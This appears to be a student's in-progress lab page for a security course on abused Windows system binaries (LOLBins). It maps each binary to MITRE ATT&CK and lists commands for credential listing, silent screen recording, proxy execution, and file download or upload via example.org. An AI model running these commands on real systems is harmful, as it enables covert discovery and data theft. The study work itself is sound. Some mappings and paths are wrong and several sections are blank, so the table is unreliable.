## [Module 3](https://github.com/sophialevasseur/SEC-335/wiki/Module-3)

# 🌲Task 1: LOLBin Identification and Documentation🌲 
### ⭐Objective⭐
Read both advisories and extract every LOLBin referenced. Update your Tech Journal mapping each binary to its legitimate purpose, abuse capability, and MITRE ATT&CK technique ID.

<img width="726" height="100" alt="image" src="https://github.com/user-attachments/assets/890c2161-24c7-47c5-ad62-2eec2db5495e" />

***
### ⭐Steps⭐
1. Open both advisories (ACSC and NSA/CISA PDF).
2. Scan for every Windows binary mentioned as abused by threat actors.
3. For each binary, record:
   * Binary name and full path (e.g., C:\Windows\System32\certutil.exe)
   * Its legitimate, intended function
   * How threat actors abuse it
   * The applicable MITRE ATT&CK technique and sub-technique ID (Search for the binary on the Mitre ATT&CK site)
4. Document at least 12 distinct LOLBins. Prioritize binaries that appear in both advisories.

| # | 🌻Binary🌻 | 🌻Path🌻 | 🌻Legitimate Purpose🌻 | 🌻Abuse Method🌻 | 🌻MITRE ATT&CK ID🌻 | 🌻MITRE ATT&CK technique🌻 | 
| - | - | - | - | - | - | - | 
| 0️⃣1️⃣ | `powershell.exe` | C:\Windows\System32\ WindowsPowerShell\v1.0\ powershell.exe | "Opens a new instance of the command prompt" | Queried Windows, Security event logs and exported results to .dat files to track logon activity and identify lateral-movement targets | T1059.001 | Execution / Persistence, & Defense Impairment | 
| 0️⃣2️⃣ | `wmic.exe` | C:\Windows\System32\ntdsutil.exe | WMI command-line interface for system management. Used to enumerate running processes | "The actor has executed the following command to gather information about local drives" | T1082 | Execution, Discovery, & Lateral Movement |
| 0️⃣3️⃣ | `ntdsutil.exe` | C:\Windows\System32\ntdsutil.exe | AD database maintenance utility | Used by attackers to AD database and registry hives from a domain controller | T1003.003 | Credential Access | 
| 0️⃣4️⃣ | `netsh.exe` | C:\Windows\System32\netsh.exe | Scripting utility used to interact with networking components on local or remote systems | Adversaries write registry values under _HKLM\SOFTWARE\Microsoft\Netsh_ to register their own malicious DLL | S0108 | Persistence & Lateral Movement |
| 0️⃣5️⃣ | `vssadmin.exe` | C:\Windows\System32\vssadmin.exe | Volume Shadow Copy Service admin tool | Adversaries may delete or remove built-in data and turn off services designed to aid in the recovery of a corrupted system to prevent recovery. | T1490 | Defense Impairment |
| 0️⃣6️⃣ | `certutil.exe`  | C:\Windows\System32\certutil.exe | Used to obtain certificate authority information and configure Certificate Services | Because it is signed by Microsoft, and pre-installed on all Windows systems, threat actors use it to bypass traditional security controls and signature-based detection | S0160 | Execution & Defense Impairment |
| 0️⃣7️⃣ | `reg.exe` | C:\Windows\System32\reg.exe | Registry editor CLI, used for registry querying, including enumerating stored PuTTY session data. | Used to query, modify, or delete entries in the Windows Registry | S0075 | Persistence & Credential Access |
| 0️⃣8️⃣ | `netstat.exe` | C:\Windows\System32\netstat.exe | An operating system utility that displays active TCP connections, listening ports, and network statistics | Adversaries may attempt to get a listing of network connections to or from the compromised system they are currently accessing or from remote systems by querying for information over the network. | S0104 | Discovery |
| 0️⃣9️⃣ | `tasklist.exe`  | C:\Windows\System32\tasklist.exe | Displays a list of applications and services with their Process IDs | Can be used to discover processes running on a system | S0057 | Discovery |
| 1️⃣0️⃣ | `net.exe` | C:\Windows\System32\net.exe | Used in command-line operations for control of users, groups, services, and network connections. | Used for gathering system and network information for Discovery, moving laterally through SMB/Windows Admin Shares using net use commands, and interacting with services | S0039 | Discovery & Lateral Movement |
| 1️⃣1️⃣ | `quser.exe` | C:\Windows\System32\quser.exe | Displays information about logged-on user sessions | Used to identify currently logged-on users and active sessions | T1033 / T1057 | Discovery |
| 1️⃣2️⃣ | `whoami.exe` | C:\Windows\System32\whoami.exe | Displays current user/privilege context | Used to verify integrity level, username, and whether they landed in a low-privileged or high-privileged context | T1033 | Discovery |

### ❓Questions to Answer❓
1. Which LOLBin appears in both advisories? 
   * 
2. Why do state-sponsored actors prefer LOLBins over custom malware? 
   * 
3. What is the "living off the land" naming convention based on?
   * 
 

# 🌲Task 2: Discovery and Reconnaissance LOLBin Execution🌲
### ⭐Objective⭐
Execute LOLBins used for system discovery and reconnaissance. Capture output and explain what each reveals to an attacker.

From the threat reports, select 8 LOLBins that are used for discovery and reconnaissance. The advisories reference binaries such as system information gatherers, network configuration tools, user enumeration utilities, process listing tools, domain trust explorers, and credential discovery commands.

### ⭐Steps/prep⭐
For each LOLBin you select:
   1. Figure out the correct command and flags to run
   2. Execute it on your Windows 10 VM
   3. Capture the output (screenshot)
   4. Explain what the output reveals to an attacker
   5. Map it to a MITRE ATT&CK technique

## 🌹Reconnaissance & System Discovery LOLBins🌹 
### 1: 🌻`ipconfig`🌻
* The exact command you ran:
   *  `ipconfig /all`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
    * An attacker can use `inconfig` in the discovery portion of their attack, learning crucial information about a users system such as ipv4/6, subnet mask, default gateway, DNS servers, etc. 
* The MITRE ATT&CK technique ID:
   * ipconfig: **S0100**
   * System Network Configuration Discovery: **T1016**

### 2: 🌻`Cmdkey`🌻
* The exact command you ran:
   *  `cmdkey /list`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * By running the `cmdkey` lolbin, attackers expose the contents of the _Windows Credential Manager_ for the current user session.
* The MITRE ATT&CK technique ID:
   * Credentials from Password Stores: **T1555**
   * Windows Credential Manager: **T1555.004**
* [Source](https://lolbas-project.github.io/lolbas/Binaries/Cmdkey/)

### 3: 🌻`arp`🌻
* The exact command you ran:
   *  `arp -a`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * This command shows attackers all the hosts on the same subnet as their victim. It can be used to find neighboring machines without sending any network traffic out.
* The MITRE ATT&CK technique ID:
   * ARP cache poisoning: **T1557.002**
   * Adversary-in-the-Middle: **T1557**
   * arp: **S0099**

### 4: 🌻`Psr`🌻
* The exact command you ran:
   *  `psr.exe /start /output C:\Windows\Temp\file.zip /sc 1 /gui 0`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * Attackers use silent command-line switches to record user screen actions, mouse clicks, and keyboard inputs into an encrypted ZIP file containing an MHTML report.
* The MITRE ATT&CK technique ID:
   * Screen Capture: **T1113**
   * Archive via Utility: **T1560.001**
* [Source](https://lolbas-project.github.io/lolbas/Binaries/Psr/)

### 5: 🌻`systeminfo`🌻
1. The exact command you ran:
   *  `systeminfo`
2. a screenshot of YOUR output:


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
    * The `systeminfo` command gives an attacker access to the Windows OS config, hardware architecture, and patch level. This kind of information is ideal for an attacker to find in the discovery phase because they have obtained all necessary info to plan privilege escalation and lateral movement. 
4. The MITRE ATT&CK technique ID:
    * System Information Discovery: **T1082**
    * Software ID: **S0096** 


### 6: 🌻`tasklist`🌻
1. The exact command you ran:
   *  `tasklist /v`
2. a screenshot of YOUR output:


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
    * Running the `tasklist` command will give an attacker a map of all the running processes and system architecture on their target machine.
4. The MITRE ATT&CK technique ID:
    * Process Discovery: **T1057**
    * Software ID: **S0057**

### 7: 🌻`nltest`🌻
1. The exact command you ran:
   *  
2. a screenshot of YOUR output:


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
    * The command `nltest` is useful to attackers after they gain access to a systems AD. Once they are in they can use it for reconnaissance, domain enumeration, and identifying trust relationships. 
4. The MITRE ATT&CK technique ID:
    * Domain trust discovery: **T1482**
    * Software ID: **S0359**


### 8: 🌻`gpresult`🌻
1. The exact command you ran:
   *  `gpresult /r`
2. a screenshot of YOUR output:


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
    * The `gpresult` command essentially gives attackers a list of the organizations AD security policies and the network architecture of the compromised machine. 
4. The MITRE ATT&CK technique ID:
    * Group Policy enumeration: **T1615**

### ❓Questions to Answer❓
1. Which binary revealed the most useful information for lateral movement? 
   * ...
2. Which binary's output would be most suspicious to a defender? 
   * ...
3. Why might a threat actor use wmic.exe instead of PowerShell for system queries?
   * ...

# 🌲Task 3: Execution, Download, and Defense Evasion LOLBin Execution🌲
### ⭐Objective⭐
Execute LOLBins used for file download, code execution, and defense evasion. Capture output and explain how each technique evades detection.

From the threat reports, select 6 LOLBins that are used for execution, download, or defense evasion. The advisories reference binaries used to download remote files, execute scripts without writing to disk, run code through legitimate system utilities, and bypass application allowlisting.

### ⭐Steps⭐
* For each LOLBin you select:
   1. Figure out the correct command and flags to run
   2. Execute a benign demonstration on your Windows 10 VM (create a C:\temp folder first, clean up after each test)
   3. Capture the output (screenshot)
   4. Explain why this technique evades detection
   5. Map it to a MITRE ATT&CK technique

## 🌹Execution, Download, or Defense Evasion LOLBins🌹
### 1: 🌻`Atbroker.exe`🌻
* The exact command you ran:
   *  `ATBroker.exe /start malware`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * EXPLAIN
* The MITRE ATT&CK technique ID:
    * System Binary Proxy Execution: **T1218**
* [Source](https://lolbas-project.github.io/lolbas/Binaries/Atbroker/)

### 2: 🌻`change.exe`🌻
* The exact command you ran:
   *  `change.exe champuser`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * If an attacker uses change.exe they can gain the ability to perform System Binary Proxy Execution.
* The MITRE ATT&CK technique ID:
    * System Binary Proxy Execution: **T1218**
* [source](https://lolbas-project.github.io/lolbas/Binaries/Change/)

### 3: 🌻`AppInstaller.exe`🌻
* The exact command you ran:
   *  `start ms-appinstaller://?source=https://www.example.org/file.exe`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * Allows attackers to bypass built-in browser warnings and security filters like Microsoft Defender SmartScreen when tricking users into installing malicious software.
* The MITRE ATT&CK technique ID:
    * Ingress Tool Transfer: **T1105**
* [Source](https://lolbas-project.github.io/lolbas/Binaries/AppInstaller/)

### 4: 🌻`ConfigSecurityPolicy.exe`🌻
* The exact command you ran:
 * Upload:
   *  `ConfigSecurityPolicy.exe C:\Windows\Temp\file.ext https://www.example.org/file.ext`
 * Download
   *  `ConfigSecurityPolicy.exe https://www.example.org/file.ext`

* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * Attackers can use `ConfigSecurityPolicy` to download malicious payloads or upload data without triggering security alarms.
* The MITRE ATT&CK technique ID:
    * Exfiltration Over Web Service: **T1567**
* 

### 5: 🌻``🌻
1. The exact command you ran:
   *  ``
2. a screenshot of YOUR output:


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * 
4. The MITRE ATT&CK technique ID:
    * : ** **

### 6: 🌻``🌻
1. The exact command you ran:
   *  ``
2. a screenshot of YOUR output:


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * 
4. The MITRE ATT&CK technique ID:
    * : ** **

### ❓Questions to Answer❓
1. Which LOLBin can download files without triggering typical firewall alerts?
   * ...
2. How can regsvr32.exe execute code without writing files to disk?
   * ...
3. Why is msbuild.exe dangerous in environments with .NET installed?
   * ...
